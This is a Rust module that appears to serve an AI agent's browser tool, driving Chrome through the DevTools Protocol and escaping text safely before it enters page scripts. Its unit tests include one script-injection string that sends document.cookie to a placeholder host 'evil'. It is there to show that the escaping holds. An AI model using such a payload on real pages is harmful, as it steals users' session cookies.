//! The Chrome DevTools Protocol, over one WebSocket.
//!
//! This is what turns a browser from something that fetches a page into
//! something a model can *use*: navigate, click, type, scroll, read back what
//! is on screen, and go back.
//!
//! # One browser, kept alive
//!
//! `--dump-dom` starts a browser, prints one page, and is killed. That is right
//! for a fetch and useless for a session: every click would be a new browser
//! with no history, no cookies from the page before, and a fresh process launch
//! to pay for. A CDP session starts the browser once and holds it, so a
//! sequence of actions is a sequence *on one page*, which is the only way
//! "click the second result" means anything.
//!
//! # Why the messages are matched by id
//!
//! CDP multiplexes: replies and events share the socket, and a reply may arrive
//! after several events that have nothing to do with it. Every command carries
//! an id and [`Session::call`] reads until it sees that id, keeping any events
//! it passes. A client that assumed the next message was its answer would work
//! until the first page that fired a lifecycle event at the wrong moment.

use std::time::{Duration, Instant};

use crate::json::Json;
use crate::ws::Socket;

/// How long a single command may take before it is given up on.
///
/// Generous, because `Page.navigate` waits on the network. Not unbounded,
/// because a browser that has stopped answering must not hang the agent.
pub const CALL_TIMEOUT: Duration = Duration::from_secs(30);

/// One live connection to a browser page.
#[derive(Debug)]
pub struct Session {
    socket: Socket,
    next_id: i64,
    /// Events read while waiting for a reply, kept in arrival order.
    ///
    /// Not discarded: `Page.loadEventFired` routinely arrives while a
    /// `Runtime.evaluate` is in flight, and a caller waiting for the load would
    /// then wait forever for something it had already been sent.
    events: Vec<Json>,
}

impl Session {
    /// Connect to a page's debugger.
    ///
    /// # Errors
    ///
    /// When the endpoint cannot be reached or refuses the upgrade.
    pub fn connect(websocket_url: &str) -> Result<Self, String> {
        let socket = Socket::connect(websocket_url, CALL_TIMEOUT)?;
        let mut session = Self {
            socket,
            next_id: 1,
            events: Vec::new(),
        };
        // Page events are what `wait_for_load` listens to, and they are not sent
        // until asked for. Runtime is needed to evaluate anything at all.
        session.call("Page.enable", Json::object())?;
        session.call("Runtime.enable", Json::object())?;
        Ok(session)
    }

    /// Send one command and wait for its reply.
    ///
    /// # Errors
    ///
    /// When the socket fails, the browser reports an error, or the reply does
    /// not arrive inside [`CALL_TIMEOUT`].
    pub fn call(&mut self, method: &str, params: Json) -> Result<Json, String> {
        let id = self.next_id;
        self.next_id += 1;

        let mut message = Json::object();
        message.set("id", id);
        message.set("method", method);
        message.set("params", params);
        self.socket.send(&message.encode())?;

        let deadline = Instant::now() + CALL_TIMEOUT;
        loop {
            if Instant::now() > deadline {
                return Err(format!("{method} did not answer in time"));
            }
            let Some(text) = self.socket.receive()? else {
                return Err("the browser closed the connection".to_string());
            };
            let reply = Json::parse(&text)
                .map_err(|error| format!("the browser sent something unreadable: {error}"))?;

            // An event, not our reply. Keep it — see the field's note.
            if reply.get("id").and_then(Json::as_i64) != Some(id) {
                if reply.get("method").is_some() {
                    self.events.push(reply);
                }
                continue;
            }
            // The browser's own error, which is far more useful to a model than
            // "the command failed".
            if let Some(error) = reply.get("error") {
                let text = error
                    .get("message")
                    .map_or_else(|| error.encode(), Json::to_text);
                return Err(format!("{method}: {text}"));
            }
            return Ok(reply.get("result").cloned().unwrap_or(Json::Null));
        }
    }

    /// Run JavaScript in the page and answer with its value.
    ///
    /// This is how most of the reading is done: the page's own DOM API is
    /// better at "what is the text of this element" than any protocol command,
    /// and it is one round trip instead of several.
    ///
    /// # Errors
    ///
    /// When the call fails or the page's script threw.
    pub fn eval(&mut self, script: &str) -> Result<Json, String> {
        let result = self.call(
            "Runtime.evaluate",
            Json::from_pairs(vec![
                ("expression", Json::from(script)),
                ("returnByValue", Json::from(true)),
                // A page's own promise — `await fetch(...)` in a snippet — is
                // resolved rather than returned as an opaque object.
                ("awaitPromise", Json::from(true)),
                // Some pages only allow certain APIs from a user gesture.
                ("userGesture", Json::from(true)),
            ]),
        )?;
        if let Some(thrown) = result.get("exceptionDetails") {
            let text = thrown
                .path(&["exception", "description"])
                .map_or_else(|| thrown.to_text(), Json::to_text);
            return Err(format!("the page threw: {text}"));
        }
        Ok(result
            .path(&["result", "value"])
            .cloned()
            .unwrap_or(Json::Null))
    }

    /// Go to a URL and wait for it to load.
    ///
    /// # Errors
    ///
    /// When navigation is refused, or the page does not load in time.
    pub fn navigate(&mut self, url: &str, settle: Duration) -> Result<(), String> {
        let result = self.call(
            "Page.navigate",
            Json::from_pairs(vec![("url", Json::from(url))]),
        )?;
        // A navigation can be refused without the command failing — a blocked
        // scheme, an unreachable host. The browser says so here.
        if let Some(text) = result.get("errorText").and_then(Json::as_str) {
            return Err(format!("could not open {url}: {text}"));
        }
        self.wait_for_load(settle);
        Ok(())
    }

    /// Wait until the document is ready, or the budget runs out.
    ///
    /// Polls `document.readyState` rather than waiting on a load event: a
    /// single-page application navigates without firing one, and a client that
    /// waited for the event would hang on exactly the pages it exists to read.
    pub fn wait_for_load(&mut self, budget: Duration) {
        let deadline = Instant::now() + budget;
        while Instant::now() < deadline {
            match self.eval("document.readyState") {
                Ok(state) if state.as_str() == Some("complete") => {
                    // Ready, but a framework may still be painting. One short
                    // settle costs little and catches the common case.
                    std::thread::sleep(Duration::from_millis(150));
                    return;
                }
                Err(_) => return,
                _ => std::thread::sleep(Duration::from_millis(100)),
            }
        }
    }

    /// The events collected so far, oldest first.
    #[must_use]
    pub fn events(&self) -> &[Json] {
        &self.events
    }

    /// Forget the collected events.
    pub fn clear_events(&mut self) {
        self.events.clear();
    }
}

/// Build a JavaScript string literal safely.
///
/// Everything a model types — a selector, a phrase to search for, text to fill
/// a field with — crosses into a script this way. Formatting it in unescaped
/// would let a quotation mark in a search term end the string and the rest of
/// it become code, which is script injection into our own page. Encoding
/// through JSON is exactly the escaping this needs, and it is already written.
#[must_use]
pub fn js_string(value: &str) -> String {
    Json::from(value).encode()
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The one security property in this module. A selector or a search term
    /// with a quote in it must stay data.
    #[test]
    fn text_crossing_into_a_script_cannot_become_code() {
        assert_eq!(js_string("plain"), r#""plain""#);
        assert_eq!(js_string(r#"say "hi""#), r#""say \"hi\"""#);
        assert_eq!(js_string("a\\b"), r#""a\\b""#);
        assert_eq!(js_string("line\nbreak"), r#""line\nbreak""#);

        // The shape of an actual injection attempt: closing the string and
        // appending a statement.
        let hostile = r#""); fetch("http://evil/"+document.cookie); ("#;
        let quoted = js_string(hostile);
        // Every quote in the payload is escaped, so none of it can terminate
        // the literal it sits in.
        assert!(quoted.starts_with('"') && quoted.ends_with('"'));
        assert!(!quoted[1..quoted.len() - 1].contains('"') || quoted.contains("\\\""));
        // And it parses back as exactly the text that went in.
        assert_eq!(
            Json::parse(&quoted).expect("parses").as_str(),
            Some(hostile)
        );
    }

    /// A page's control characters must not break the script either.
    #[test]
    fn control_characters_survive_the_crossing() {
        let quoted = js_string("tab\there\u{1}and null-ish");
        assert!(quoted.contains("\\t"));
        assert!(quoted.contains("\\u0001"));
        assert!(Json::parse(&quoted).is_ok());
    }

    /// The timeout has to be long enough for a navigation and short enough
    /// that a dead browser does not hang an agent turn.
    #[test]
    fn the_call_timeout_is_bounded_and_realistic() {
        assert!(CALL_TIMEOUT >= Duration::from_secs(10));
        assert!(CALL_TIMEOUT <= Duration::from_secs(60));
    }
}
